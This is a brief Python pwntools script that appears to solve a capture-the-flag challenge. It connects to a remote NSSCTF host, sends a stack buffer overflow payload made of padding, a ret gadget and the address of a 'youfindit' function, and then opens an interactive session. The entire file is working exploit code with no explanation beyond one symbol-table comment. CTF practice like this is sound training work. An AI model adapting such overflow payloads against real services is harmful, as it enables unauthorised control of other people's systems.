from pwn import *
context(os = 'linux', arch = 'amd64', log_level = 'debug')
p = remote("node5.anna.nssctf.cn", 26478)
# youfindit	.text	0000000000401230	00000034	00000008		R	.	.	.	.	.	B	.	.	.
ret_ = 0x40101a
payload = flat(b'a' * (0xC + 0x8), p64(ret_), p64(0x401230))
p.sendline(payload)
p.interactive()